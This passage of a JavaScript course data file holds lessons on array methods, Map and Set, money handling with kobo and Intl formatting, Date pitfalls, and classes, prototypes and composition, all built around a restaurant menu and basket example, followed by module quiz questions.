  { name: 'Dodo', price: 500, category: 'Sides' },
  { name: 'Moi moi', price: 700, category: 'Sides' },
  { name: 'Zobo', price: 400, category: 'Drinks' },
  { name: 'Chapman', price: 900, category: 'Drinks' },
];
const byCategory = Object.groupBy(menu, (dish) => dish.category);
console.log(Object.keys(byCategory)); // → ['Mains', 'Sides', 'Drinks']
console.log(byCategory.Drinks.map((d) => d.name)); // → ['Zobo', 'Chapman']
\`\`\`

Each key holds an array of the items in that group. For older environments, the same thing with reduce is \`acc[key] ??= []; acc[key].push(item)\`.

#### 3. Sorting properly

\`sort\` has two surprises:

1. **Without a comparator, it sorts as text.** \`[1500, 400, 2000].sort()\` gives \`[1500, 2000, 400]\`, because "1" comes before "4".
2. **It changes the original array.**

Give a **comparator** that returns a negative number if \`a\` comes first, positive if \`b\` comes first, and 0 if they're equal. For numbers, \`a - b\` sorts ascending:

\`\`\`js
const menu = [
  { name: 'Jollof rice', price: 1500, category: 'Mains' },
  { name: 'Fried rice', price: 1600, category: 'Mains' },
  { name: 'Chicken', price: 2000, category: 'Mains' },
  { name: 'Dodo', price: 500, category: 'Sides' },
  { name: 'Moi moi', price: 700, category: 'Sides' },
  { name: 'Zobo', price: 400, category: 'Drinks' },
  { name: 'Chapman', price: 900, category: 'Drinks' },
];
const cheapestFirst = menu.toSorted((a, b) => a.price - b.price);
console.log(cheapestFirst[0].name); // → Zobo
console.log(menu[0].name); // → Jollof rice

const aToZ = menu.toSorted((a, b) => a.name.localeCompare(b.name));
console.log(aToZ.map((d) => d.name).slice(0, 3)); // → ['Chapman', 'Chicken', 'Dodo']
\`\`\`

- \`toSorted\` (2023, all modern browsers and Node 20+) returns a **new** sorted array and leaves the original alone. Use \`[...menu].sort(...)\` in older environments.
- \`localeCompare\` sorts text correctly, including accents and different languages.
- To sort by category, then price: \`a.category.localeCompare(b.category) || a.price - b.price\`. When the first comparison is 0 (same category), \`||\` moves on to the second.

#### 4. Finding and checking

| Method | Returns |
|---|---|
| \`find(fn)\` | The first matching item, or \`undefined\` |
| \`findIndex(fn)\` | Its position, or -1 |
| \`some(fn)\` | \`true\` if **any** item matches |
| \`every(fn)\` | \`true\` if **all** items match |
| \`includes(value)\` | \`true\` if the value is in the array |
| \`flatMap(fn)\` | Maps, then flattens one level |

\`\`\`js
const menu = [
  { name: 'Jollof rice', price: 1500, category: 'Mains' },
  { name: 'Fried rice', price: 1600, category: 'Mains' },
  { name: 'Chicken', price: 2000, category: 'Mains' },
  { name: 'Dodo', price: 500, category: 'Sides' },
  { name: 'Moi moi', price: 700, category: 'Sides' },
  { name: 'Zobo', price: 400, category: 'Drinks' },
  { name: 'Chapman', price: 900, category: 'Drinks' },
];
console.log(menu.find((d) => d.price > 1800).name); // → Chicken
console.log(menu.some((d) => d.category === 'Desserts')); // → false
console.log(menu.every((d) => d.price < 5000)); // → true
\`\`\`

#### 5. Pipelines: small steps, chained

Chain methods so each step does one thing:

\`\`\`js
const menu = [
  { name: 'Jollof rice', price: 1500, category: 'Mains' },
  { name: 'Fried rice', price: 1600, category: 'Mains' },
  { name: 'Chicken', price: 2000, category: 'Mains' },
  { name: 'Dodo', price: 500, category: 'Sides' },
  { name: 'Moi moi', price: 700, category: 'Sides' },
  { name: 'Zobo', price: 400, category: 'Drinks' },
  { name: 'Chapman', price: 900, category: 'Drinks' },
];
const drinksText = menu
  .filter((d) => d.category === 'Drinks')
  .toSorted((a, b) => b.price - a.price)
  .map((d) => \`\${d.name} ₦\${d.price}\`)
  .join(', ');
console.log(drinksText); // → Chapman ₦900, Zobo ₦400
\`\`\`

Read it top to bottom: *drinks, most expensive first, as text, joined with commas.* Each line is easy to test on its own.

#### 6. Tolu's search box, part 1

Mrs Adeyemi wants a search box. The logic, before any page code:

\`\`\`js
const menu = [
  { name: 'Jollof rice', price: 1500, category: 'Mains' },
  { name: 'Fried rice', price: 1600, category: 'Mains' },
  { name: 'Chicken', price: 2000, category: 'Mains' },
  { name: 'Dodo', price: 500, category: 'Sides' },
  { name: 'Moi moi', price: 700, category: 'Sides' },
  { name: 'Zobo', price: 400, category: 'Drinks' },
  { name: 'Chapman', price: 900, category: 'Drinks' },
];
function searchMenu(items, text) {
  const term = text.trim().toLowerCase();
  if (term === '') return items;
  return items.filter((d) => d.name.toLowerCase().includes(term));
}
console.log(searchMenu(menu, ' RICE ').map((d) => d.name)); // → ['Jollof rice', 'Fried rice']
console.log(searchMenu(menu, '').length); // → 7
\`\`\`

Keeping logic in small functions like this, separate from the page, makes it easy to test (Module 6). In Module 6 you'll also stop it running on every keystroke.

#### 7. Your turn

1. Use \`reduce\` to find the most expensive dish (hint: keep the best item so far).
2. Use \`Object.groupBy\` and \`reduce\` together to get the **average price per category**.
3. Sort the menu by category A to Z, then by price, lowest first.

#### 8. Learn more

- [MDN: Array.prototype.reduce()](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Array/reduce)
- [MDN: Object.groupBy()](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Object/groupBy)
- [MDN: Array.prototype.sort()](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Array/sort)
- [MDN: Array.prototype.toSorted()](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Array/toSorted)
- [MDN: String.prototype.localeCompare()](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/String/localeCompare)
- [MDN: Array.prototype.flatMap()](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Array/flatMap)`,
          lecture_notes: `#### Key points
- reduce carries an accumulator through an array; always give a starting value.
- Object.groupBy groups items into arrays by a key (modern browsers, Node 21+).
- sort() without a comparator sorts as text and changes the array; use (a, b) => a - b and toSorted.
- localeCompare sorts text properly; chain comparisons with ||.
- Build pipelines of small steps: filter, sort, map, join; keep logic in small testable functions.

#### Words to know
- **Accumulator:** the running result that reduce passes from item to item.
- **Comparator:** a function that tells sort which of two items comes first.
- **Pipeline:** a chain of small data steps, each feeding the next.`,
          duration_seconds: 2700,
          position: 1,
          is_free_preview: false,
          is_completed: false,
        },
        {
          id: 'les_j2_02_02',
          section_id: 'sec_j2_02',
          title: '2.2 Map, Set, money and dates',
          type: 'article',
          summary: 'Map for lookups, Set for unique values, floating-point money, Intl.NumberFormat and Date traps.',
          implementation_tip: 'Store money as whole kobo or cents.',
          content: `### Map, Set, money and dates

Plain objects and arrays can do a lot, but JavaScript has better tools for some jobs: **Map** for lookups, **Set** for unique values, and **Intl** for showing numbers and dates the way people expect. This lesson also tackles two classic bugs: floating-point money and month numbers.

#### 1. Map: a proper dictionary

A **Map** stores key–value pairs, like an object, but:

- keys can be **any type** (numbers, objects), not just text;
- it keeps keys in the **order you added them**;
- it has a \`size\`, and clear methods: \`set\`, \`get\`, \`has\`, \`delete\`.

\`\`\`js
const stock = new Map();
stock.set('Jollof rice', 20).set('Zobo', 0).set('Dodo', 12);

console.log(stock.get('Dodo')); // → 12
console.log(stock.has('Chicken')); // → false
console.log(stock.size); // → 3

for (const [dish, left] of stock) {
  if (left === 0) console.log(\`\${dish} is sold out\`); // → Zobo is sold out
}
\`\`\`

Use a Map when keys are added and removed while the program runs (stock levels, a cache, a basket keyed by dish). Use a plain object for fixed records with known property names, like a single dish.

#### 2. Set: unique values

A **Set** holds each value once:

\`\`\`js
const ordered = ['Zobo', 'Jollof rice', 'Zobo', 'Dodo', 'Jollof rice'];
const unique = new Set(ordered);
console.log(unique.size); // → 3
console.log([...unique]); // → ['Zobo', 'Jollof rice', 'Dodo']

const favourites = new Set(['Zobo', 'Chapman']);
console.log(favourites.has('Zobo')); // → true
\`\`\`

\`[...new Set(array)]\` is the standard one-line way to remove duplicates. \`set.has(x)\` is also much faster than \`array.includes(x)\` for big lists, because it doesn't check every item.

![Map versus Set versus plain object: a Map stores keys with values in insertion order with get, set and has; a Set stores unique values only; a plain object is best for a fixed record such as one dish.](/lesson-images/javascript-level-2/map-set.svg)

#### 3. The floating-point money bug

\`\`\`js
console.log(0.1 + 0.2); // → 0.30000000000000004
console.log(0.1 + 0.2 === 0.3); // → false
\`\`\`

Computers store numbers in binary, and most decimals can't be stored exactly. Add up enough prices with kobo (or cents) and totals drift by tiny amounts, enough to show \`₦1,050.0000000002\` or to make a "free delivery from ₦10,000" check fail at exactly ₦10,000.00.

Two reliable fixes:

1. **Store money in the smallest unit as whole numbers**: kobo instead of naira (₦15.50 is 1550 kobo). Whole numbers add up exactly. Convert to naira only for display.
2. **Round at the end** for display only: \`Math.round(value * 100) / 100\`.

\`\`\`js
const pricesInKobo = [150050, 40025];
const totalKobo = pricesInKobo.reduce((s, p) => s + p, 0);
console.log(totalKobo); // → 190075
console.log(totalKobo / 100); // → 1900.75
\`\`\`

Chop Corner's prices are whole naira, so it's safe today. The moment Mrs Adeyemi adds a 7.5% service charge, kobo matters.

#### 4. Showing money with Intl.NumberFormat

Never build currency text by hand. \`Intl.NumberFormat\` handles symbols, commas and decimals for each country:

\`\`\`js
const naira = new Intl.NumberFormat('en-NG', { style: 'currency', currency: 'NGN' });
console.log(naira.format(10800)); // → ₦10,800.00

const whole = new Intl.NumberFormat('en-NG', { style: 'currency', currency: 'NGN', maximumFractionDigits: 0 });
console.log(whole.format(10800)); // → ₦10,800

const pct = new Intl.NumberFormat('en-NG', { style: 'percent', maximumFractionDigits: 1 });
console.log(pct.format(0.075)); // → 7.5%
\`\`\`

Create the formatter **once** and reuse it, because creating one is slow compared with using it. Other examples: \`'en-GH'\` with \`'GHS'\` for Ghana cedis, \`'en-KE'\` with \`'KES'\` for Kenyan shillings.

#### 5. Dates without the classic bugs

The \`Date\` object has traps:

- **Months start at 0**: \`new Date(2027, 0, 15)\` is **15 January**. December is 11.
- Dates include a **time and time zone**. \`new Date('2027-01-15')\` means midnight **UTC**, which can show as 14 January in some time zones.
- Dates are **mutable**: \`setDate\` changes the original.

\`\`\`js
const opening = new Date(2027, 0, 15, 9, 30);
console.log(opening.getMonth()); // → 0
console.log(opening.getFullYear()); // → 2027

const fmt = new Intl.DateTimeFormat('en-NG', { weekday: 'long', day: 'numeric', month: 'long', hour: '2-digit', minute: '2-digit', hour12: false });
console.log(fmt.format(opening)); // → Friday, 15 January at 09:30
\`\`\`

For opening hours, store simple values, such as \`{ opens: '09:00', closes: '21:00' }\`, and compare them as text in \`'HH:MM'\` form, which sorts correctly. For serious date work, there's a newer built-in called **Temporal**, now arriving in browsers, and libraries such as \`date-fns\` today.

![Three Date traps: months count from 0 so January is 0; a date-only string means midnight UTC and can show as the previous day; and set methods change the original date.](/lesson-images/javascript-level-2/date-traps.svg)

#### 6. Tolu's stock check

Using a Map for stock and a Set for sold-out dishes:

\`\`\`js
const stock = new Map([['Jollof rice', 3], ['Zobo', 0], ['Dodo', 5]]);
const soldOut = new Set([...stock].filter(([, left]) => left === 0).map(([dish]) => dish));
console.log(soldOut.has('Zobo')); // → true

function canAdd(dish, qty) {
  return (stock.get(dish) ?? 0) >= qty;
}
console.log(canAdd('Jollof rice', 4)); // → false
\`\`\`

\`[, left]\` skips the first item when destructuring: we only need the number.

#### 7. Your turn

1. Build a Map of dish → price from the menu with \`new Map(menu.map((d) => [d.name, d.price]))\`, then look up Chapman.
2. Format ₦1,234,567.5 as naira with two decimals.
3. Create a date for your next birthday and format it with the weekday shown.

#### 8. Learn more

- [MDN: Map](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Map)
- [MDN: Set](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Set)
- [MDN: Intl.NumberFormat](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Intl/NumberFormat)
- [MDN: Intl.DateTimeFormat](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Intl/DateTimeFormat)
- [MDN: Date](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Date)`,
          lecture_notes: `#### Key points
- Map: key → value with any key type, insertion order, size, get/set/has/delete.
- Set: unique values; [...new Set(arr)] removes duplicates; has() is fast.
- 0.1 + 0.2 isn't exactly 0.3: store money in kobo or cents as whole numbers, round only for display.
- Use Intl.NumberFormat for currency and Intl.DateTimeFormat for dates; create formatters once.
- Date months start at 0, date-only strings are UTC, and set methods change the original.

#### Words to know
- **Map:** a collection of key–value pairs with any type of key.
- **Set:** a collection where each value appears once.
- **Locale:** a language and region setting, such as en-NG, that controls formatting.`,
          duration_seconds: 2700,
          position: 2,
          is_free_preview: false,
          is_completed: false,
        },
        {
          id: 'les_j2_02_03',
          section_id: 'sec_j2_02',
          title: '2.3 Module 2 quiz',
          type: 'quiz',
          summary: 'Check your understanding of working with data.',
          duration_seconds: 420,
          position: 3,
          is_free_preview: false,
          is_completed: false,
          quiz_questions: [
            {
              id: 'q_j2_09',
              lesson_id: 'les_j2_02_03',
              question: 'What is the second argument in arr.reduce(fn, 0)?',
              options: [
                'The value reduce returns if the callback function fails',
                'The number of items at the start of the array to skip',
                'The starting value of the accumulator',
                'The position in the array to start reducing from',
              ],
              position: 1,
            },
            {
              id: 'q_j2_10',
              lesson_id: 'les_j2_02_03',
              question: 'What does [1500, 400, 2000].sort() return?',
              options: [
                '[2000, 1500, 400]',
                '[1500, 2000, 400]',
                '[400, 1500, 2000]',
                '[400, 2000, 1500]',
              ],
              position: 2,
            },
            {
              id: 'q_j2_11',
              lesson_id: 'les_j2_02_03',
              question: 'Which comparator sorts dishes by price, lowest first?',
              options: [
                '(a, b) => a.price > b.price',
                '(a, b) => a.price - b.price',
                '(a, b) => a.name - b.name',
                '(a, b) => b.price - a.price',
              ],
              position: 3,
            },
            {
              id: 'q_j2_12',
              lesson_id: 'les_j2_02_03',
              question: 'How is toSorted different from sort?',
              options: [
                'It returns a new array and leaves the original unchanged',
                'It removes any duplicate values from the array while it is sorting',
                'It only sorts numbers and quietly ignores any text in the array',
                'It always sorts in reverse order, putting the largest value first',
              ],
              position: 4,
            },
            {
              id: 'q_j2_13',
              lesson_id: 'les_j2_02_03',
              question: 'What does Object.groupBy(menu, d => d.category) return?',
              options: [
                'An object whose keys are categories and values are arrays of dishes',
                'An array of every dish on the menu, sorted alphabetically by its category',
                'A Map from each dish name to its price, grouped into pairs by the dish name',
                'The total number of different categories that appear anywhere in the menu',
              ],
              position: 5,
            },
            {
              id: 'q_j2_14',
              lesson_id: 'les_j2_02_03',
              question: 'What is the quickest way to remove duplicates from an array?',
              options: [
                'arr.filter(Set.has)',
                'new Map(arr).keys()',
                '[...new Set(arr)]',
                'arr.unique(true)',
              ],
              position: 6,
            },
            {
              id: 'q_j2_15',
              lesson_id: 'les_j2_02_03',
              question: 'Why store money in kobo or cents as whole numbers?',
              options: [
                'Browsers cannot display decimal numbers at all',
                'Intl.NumberFormat only accepts whole numbers',
                'It uses much less memory than storing decimals',
                'Whole numbers add up exactly, unlike decimals',
              ],
              position: 7,
            },
            {
              id: 'q_j2_16',
              lesson_id: 'les_j2_02_03',
              question: 'What date does new Date(2027, 0, 15) create?',
              options: [
                '0 January 2027',
                '15 December 2026',
                '15 February 2027',
                '15 January 2027',
              ],
              position: 8,
            },
          ],
        },
      ],
    },
    {
      id: 'sec_j2_03',
      course_id: 'crs_javascript_level2_69',
      title: 'Module 3: Objects and classes',
      position: 4,
      lessons: [
        {
          id: 'les_j2_03_01',
          section_id: 'sec_j2_03',
          title: '3.1 Classes, getters and private fields',
          type: 'article',
          summary: 'Classes and instances, a Basket class with private fields, getters, static settings and chaining.',
          implementation_tip: 'Hide the data; expose safe methods.',
          content: `### Classes, getters and private fields

Tolu's basket is now a handful of functions and a variable that anything can change. Bugs keep creeping in: one part of the page sets a quantity to \`-1\`, another forgets the delivery rule. A **class** bundles the data and the rules together, and **private fields** stop other code from breaking them.

#### 1. A class is a blueprint

\`\`\`js
class Dish {
  constructor(name, price) {
    this.name = name;
    this.price = price;
  }

  label() {
    return \`\${this.name} ₦\${this.price}\`;
  }
}

const zobo = new Dish('Zobo', 400);
console.log(zobo.label()); // → Zobo ₦400
console.log(zobo instanceof Dish); // → true
\`\`\`

- \`class Dish\` defines the blueprint; \`new Dish(...)\` builds an **instance**.
- \`constructor\` runs once when the instance is created, setting up its data on \`this\`.
- **Methods** like \`label()\` are shared by every instance.

#### 2. The Basket class

Here's Tolu's basket as a class. Read it slowly; each part is explained below.

\`\`\`js
class Basket {
  #items = new Map();
  static FREE_DELIVERY_FROM = 10000;
  static DELIVERY_FEE = 800;

  add(dish, qty = 1) {
    if (!Number.isInteger(qty) || qty < 1) throw new Error('Quantity must be a whole number of at least 1');
    const current = this.#items.get(dish.name);
    this.#items.set(dish.name, { ...dish, qty: (current?.qty ?? 0) + qty });
    return this;
  }

  remove(name) {
    this.#items.delete(name);
    return this;
  }

  get subtotal() {
    let sum = 0;
    for (const item of this.#items.values()) sum += item.price * item.qty;
    return sum;
  }

  get delivery() {
    if (this.#items.size === 0) return 0;
    return this.subtotal >= Basket.FREE_DELIVERY_FROM ? 0 : Basket.DELIVERY_FEE;
  }

  get total() {
    return this.subtotal + this.delivery;
  }

  get count() {
    return this.#items.size;
  }
}

const basket = new Basket()
  .add({ name: 'Jollof rice', price: 1500 }, 2)
  .add({ name: 'Zobo', price: 400 }, 3);
console.log(basket.subtotal, basket.delivery, basket.total); // → 4200 800 5000
\`\`\`

![The Basket class: a private #items Map that only the class can touch; public methods add and remove; getters subtotal, delivery, total and count that calculate from the items; and static settings for free delivery from ₦10,000 and an ₦800 fee.](/lesson-images/javascript-level-2/basket-class.svg)

#### 3. Private fields with \`#\`

\`#items\` is **private**: only code inside the class can read or change it. From outside, it's simply not there:

\`\`\`js
class Basket {
  #items = new Map();
  static FREE_DELIVERY_FROM = 10000;
  static DELIVERY_FEE = 800;

  add(dish, qty = 1) {
    if (!Number.isInteger(qty) || qty < 1) throw new Error('Quantity must be a whole number of at least 1');
    const current = this.#items.get(dish.name);
    this.#items.set(dish.name, { ...dish, qty: (current?.qty ?? 0) + qty });
    return this;
  }

  remove(name) {
    this.#items.delete(name);
    return this;
  }

  get subtotal() {
    let sum = 0;
    for (const item of this.#items.values()) sum += item.price * item.qty;
    return sum;
  }

  get delivery() {
    if (this.#items.size === 0) return 0;
    return this.subtotal >= Basket.FREE_DELIVERY_FROM ? 0 : Basket.DELIVERY_FEE;
  }

  get total() {
    return this.subtotal + this.delivery;
  }

  get count() {
    return this.#items.size;
  }
}
const b = new Basket().add({ name: 'Dodo', price: 500 });
console.log(b.items); // → undefined
console.log(Object.keys(b)); // → []
\`\`\`

Writing \`b.#items\` outside the class is a **syntax error**: the code won't even run. So the only way to change the basket is through \`add\` and \`remove\`, which check their inputs. A quantity of \`-1\` can't get in:

\`\`\`js
class Basket {
  #items = new Map();
  static FREE_DELIVERY_FROM = 10000;
  static DELIVERY_FEE = 800;

  add(dish, qty = 1) {
    if (!Number.isInteger(qty) || qty < 1) throw new Error('Quantity must be a whole number of at least 1');
    const current = this.#items.get(dish.name);
    this.#items.set(dish.name, { ...dish, qty: (current?.qty ?? 0) + qty });
    return this;
  }

  remove(name) {
    this.#items.delete(name);
    return this;
  }

  get subtotal() {
    let sum = 0;
    for (const item of this.#items.values()) sum += item.price * item.qty;
    return sum;
  }

  get delivery() {
    if (this.#items.size === 0) return 0;
    return this.subtotal >= Basket.FREE_DELIVERY_FROM ? 0 : Basket.DELIVERY_FEE;
  }

  get total() {
    return this.subtotal + this.delivery;
  }

  get count() {
    return this.#items.size;
  }
}
try {
  new Basket().add({ name: 'Zobo', price: 400 }, -1);
} catch (e) {
  console.log(e.message); // → Quantity must be a whole number of at least 1
}
\`\`\`

That's **encapsulation**: hide the data, expose safe operations.

#### 4. Getters: calculated properties

\`get subtotal() { ... }\` makes \`basket.subtotal\` look like a property, but it's **calculated every time** it's read. That means it can never be out of date, unlike a \`subtotal\` variable someone forgot to update. There are also **setters** (\`set name(value) { ... }\`) for checking values on assignment, used less often.

#### 5. Static members

\`static FREE_DELIVERY_FROM = 10000\` belongs to the **class itself**, not to each basket: \`Basket.FREE_DELIVERY_FROM\`. Use static for shared settings and helper functions such as \`Basket.fromJSON(text)\`.

#### 6. Returning \`this\` for chaining

\`add\` and \`remove\` end with \`return this\`, so calls can be chained: \`new Basket().add(a).add(b)\`. It's a style choice, not a rule.

#### 7. The free-delivery check

\`\`\`js
class Basket {
  #items = new Map();
  static FREE_DELIVERY_FROM = 10000;
  static DELIVERY_FEE = 800;

  add(dish, qty = 1) {
    if (!Number.isInteger(qty) || qty < 1) throw new Error('Quantity must be a whole number of at least 1');
    const current = this.#items.get(dish.name);
    this.#items.set(dish.name, { ...dish, qty: (current?.qty ?? 0) + qty });
    return this;
  }

  remove(name) {
    this.#items.delete(name);
    return this;
  }

  get subtotal() {
    let sum = 0;
    for (const item of this.#items.values()) sum += item.price * item.qty;
    return sum;
  }

  get delivery() {
    if (this.#items.size === 0) return 0;
    return this.subtotal >= Basket.FREE_DELIVERY_FROM ? 0 : Basket.DELIVERY_FEE;
  }

  get total() {
    return this.subtotal + this.delivery;
  }

  get count() {
    return this.#items.size;
  }
}
const big = new Basket().add({ name: 'Chicken', price: 2000 }, 5);
console.log(big.subtotal, big.delivery); // → 10000 0

const empty = new Basket();
console.log(empty.total); // → 0
\`\`\`

Exactly ₦10,000 gets free delivery (\`>=\`), and an empty basket costs nothing, not ₦800. Both rules live in one place, so the whole page agrees.

#### 8. Classes or plain objects and functions?

Classes aren't always better. They're a good fit when **data and rules belong together** and the data must be protected: a basket, a timer, a connection. For simple data passed around (a dish, an order sent to the server), plain objects and functions are lighter and easier to save as JSON. Many teams, and React itself, use mostly functions. Use both, each where it fits.

#### 9. Your turn

1. Add a method \`clear()\` to \`Basket\` that empties it.
2. Add a getter \`isFreeDelivery\` that returns \`true\` when delivery is 0 and the basket isn't empty.
3. Add \`static fromArray(items)\` that builds a basket from an array of \`{ name, price, qty }\`.

#### 10. Learn more

- [MDN: classes](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Classes)
- [MDN: private properties](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Classes/Private_properties)
- [javascript.info: class basic syntax](https://javascript.info/class)`,
          lecture_notes: `#### Key points
- A class is a blueprint; new creates an instance; constructor sets up its data.
- Private fields (#name) can only be used inside the class: encapsulation.
- Methods that check their inputs keep data valid; getters calculate values so they're never stale.
- static members belong to the class itself, such as shared settings.
- Use classes when data and rules belong together; plain objects and functions for simple data.

#### Words to know
- **Instance:** one object made from a class.
- **Encapsulation:** hiding data and exposing only safe operations.
- **Getter:** a method that is read like a property.`,
          duration_seconds: 2700,
          position: 1,
          is_free_preview: false,
          is_completed: false,
        },
        {
          id: 'les_j2_03_02',
          section_id: 'sec_j2_03',
          title: '3.2 Prototypes, inheritance and composition',
          type: 'article',
          summary: 'The prototype chain, extends and super, custom error classes, and composition over inheritance.',
          implementation_tip: 'Ask: is it “is a” or “has a”?',
          content: `### Prototypes, inheritance and composition

Classes in JavaScript are built on an older idea: **prototypes**. Knowing how they work explains \`instanceof\`, method sharing and some puzzling bugs. This lesson also covers **inheritance** with \`extends\`, and why many developers prefer **composition**.

#### 1. The prototype chain

Every object has a hidden link to another object, its **prototype**. When you read a property that the object doesn't have, JavaScript looks at the prototype, then the prototype's prototype, and so on, until it finds it or reaches the end.

\`\`\`js
class Dish {
  constructor(name, price) { this.name = name; this.price = price; }
  label() { return \`\${this.name} ₦\${this.price}\`; }
}
const dodo = new Dish('Dodo', 500);

console.log(Object.keys(dodo)); // → ['name', 'price']
console.log(Object.getPrototypeOf(dodo) === Dish.prototype); // → true
console.log(dodo.hasOwnProperty('label')); // → false
\`\`\`

![The prototype chain: dodo has its own name and price; when you call dodo.label(), JavaScript doesn’t find label on dodo, so it looks at Dish.prototype, where label lives, and above that is Object.prototype, then null.](/lesson-images/javascript-level-2/prototype-chain.svg)

\`dodo\` has only \`name\` and \`price\`. \`label\` lives once on \`Dish.prototype\`, shared by every dish, which saves memory. That's what \`class\` sets up for you behind the scenes. Arrays work the same way: \`map\` and \`filter\` live on \`Array.prototype\`.

**Don't change built-in prototypes** (like adding a method to \`Array.prototype\`) in real projects. It can clash with future versions of JavaScript and with other libraries.

#### 2. Inheritance with \`extends\`

A class can **extend** another, inheriting its methods and adding or changing some:

\`\`\`js
class Dish {
  constructor(name, price) { this.name = name; this.price = price; }
  label() { return \`\${this.name} ₦\${this.price}\`; }
}

class Combo extends Dish {
  constructor(name, price, items) {
    super(name, price);
    this.items = items;
  }
  label() {
    return \`\${super.label()} (\${this.items.join(' + ')})\`;
  }
}

const lunch = new Combo('Lunch combo', 2200, ['Jollof rice', 'Zobo']);
console.log(lunch.label()); // → Lunch combo ₦2200 (Jollof rice + Zobo)
console.log(lunch instanceof Dish); // → true
\`\`\`

- \`super(name, price)\` calls the parent's constructor. In a subclass, you must call it before using \`this\`.
- \`super.label()\` calls the parent's version of a method you've replaced.
- \`instanceof Dish\` is true because \`Dish.prototype\` is in \`lunch\`'s chain.

#### 3. Custom error classes

The most useful everyday inheritance is your own **error types**, so code can tell problems apart:

\`\`\`js
class SoldOutError extends Error {
  constructor(dish) {
    super(\`\${dish} is sold out\`);
    this.name = 'SoldOutError';
    this.dish = dish;
  }
}

try {
  throw new SoldOutError('Zobo');
} catch (e) {
  if (e instanceof SoldOutError) console.log(\`Sorry: \${e.message}\`); // → Sorry: Zobo is sold out
}
\`\`\`

The page can show a friendly "sold out" message for this error, and a general "something went wrong" for anything else.

#### 4. The trouble with deep inheritance

Inheritance looks neat in small examples. In real projects, long chains like \`Item → Food → Dish → HotDish → SpicyHotDish\` cause problems:

- A change high up silently changes everything below.
- Real things don't fit one tree: is a spicy drink a \`SpicyThing\` or a \`Drink\`?
- You have to read five classes to understand one.

#### 5. Composition: build from small parts

**Composition** means giving an object the abilities it needs from small, separate pieces, rather than inheriting a whole family tree. The common advice is **"favour composition over inheritance."**

\`\`\`js
const withDiscount = (dish, percent) => ({
  ...dish,
  price: Math.round(dish.price * (1 - percent / 100)),
  onOffer: true,
});

const withSpice = (dish, level) => ({ ...dish, spice: level });

const special = withSpice(withDiscount({ name: 'Jollof rice', price: 1500 }, 10), 'hot');
console.log(special); // → { name: 'Jollof rice', price: 1350, onOffer: true, spice: 'hot' }
\`\`\`

![Inheritance versus composition: inheritance builds one tall family tree where a change at the top affects everything; composition gives each dish small abilities, such as a discount or a spice level, combined as needed.](/lesson-images/javascript-level-2/compose.svg)

Each helper does one thing, can be tested alone, and combines freely. Classes can use composition too: the \`Basket\` class *has* a \`Map\` inside it rather than *being* a kind of Map. That "has a" versus "is a" question is the simplest test of which to use.

#### 6. Your turn

1. Create \`class Drink extends Dish\` with a \`size\` property (for example \`'50cl'\`) and a \`label()\` that adds the size.
2. Create \`class ClosedError extends Error\` for orders placed outside opening hours, and catch it separately from other errors.
3. Write a \`withPortion(dish, size)\` helper that multiplies the price by 1.5 for \`'large'\`, and combine it with \`withDiscount\`.

#### 7. Learn more

- [MDN: inheritance and the prototype chain](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Inheritance_and_the_prototype_chain)
- [MDN: extends](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Classes/extends)
- [MDN: Error (including custom error types)](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Error)
- [javascript.info: class basic syntax](https://javascript.info/class)`,
          lecture_notes: `#### Key points
- Objects link to a prototype; missing properties are looked up along the prototype chain.
- Class methods live once on the prototype and are shared by every instance.
- extends inherits; call super() before using this; super.method() calls the parent's version.
- Custom error classes let code tell problems apart with instanceof.
- Favour composition over deep inheritance: ask whether something "is a" or "has a".

#### Words to know
- **Prototype:** the object another object falls back on for missing properties.
- **Inheritance:** a class getting the methods of a parent class.
- **Composition:** building objects from small, separate pieces of behaviour.`,
          duration_seconds: 2400,
          position: 2,
          is_free_preview: false,
          is_completed: false,
        },
        {
          id: 'les_j2_03_03',
          section_id: 'sec_j2_03',
          title: '3.3 Module 3 quiz',
          type: 'quiz',
          summary: 'Check your understanding of classes, prototypes and composition.',
          duration_seconds: 420,
          position: 3,
          is_free_preview: false,
          is_completed: false,
          quiz_questions: [
            {
              id: 'q_j2_17',
              lesson_id: 'les_j2_03_03',
              question: 'What does new Dish(\'Zobo\', 400) do?',
              options: [
                'Deletes the previous Dish and puts this one in',
                'Creates an instance and runs the constructor',
                'Defines the Dish class for the very first time',
                'Copies the whole Dish class into a new variable',
              ],
              position: 1,
            },
            {
              id: 'q_j2_18',
              lesson_id: 'les_j2_03_03',
              question: 'Why make #items a private field in Basket?',
              options: [
                'So outside code can only change it through checked methods',
                'So the basket loads faster when the page first opens',
                'Because private fields are required in every JavaScript class',
                'So the items are saved to localStorage automatically',
              ],
              position: 2,
            },
            {
              id: 'q_j2_19',
              lesson_id: 'les_j2_03_03',
              question: 'What is special about get subtotal() { ... }?',
              options: [
                'It is read like a property but calculated each time',
                'It makes subtotal private so outside code cannot read it',
                'It stores the subtotal permanently on the class itself',
                'It can only be called once, then it returns undefined',
              ],
              position: 3,
            },
            {
              id: 'q_j2_20',
              lesson_id: 'les_j2_03_03',
              question: 'Where does static FREE_DELIVERY_FROM live?',
              options: [
                'Inside the private #items Map of every single basket',
                'On every basket instance, each one holding its own copy',
                'In localStorage, so the value survives a page refresh',
                'On the class itself, as Basket.FREE_DELIVERY_FROM',
              ],
              position: 4,
            },
            {
              id: 'q_j2_21',
              lesson_id: 'les_j2_03_03',
              question: 'Where does a class method such as label() actually live?',
              options: [
                'A separate copy is stored on every single instance made',
                'In the global scope, available to every script on the page',
                'Once on the class’s prototype, shared by all instances',
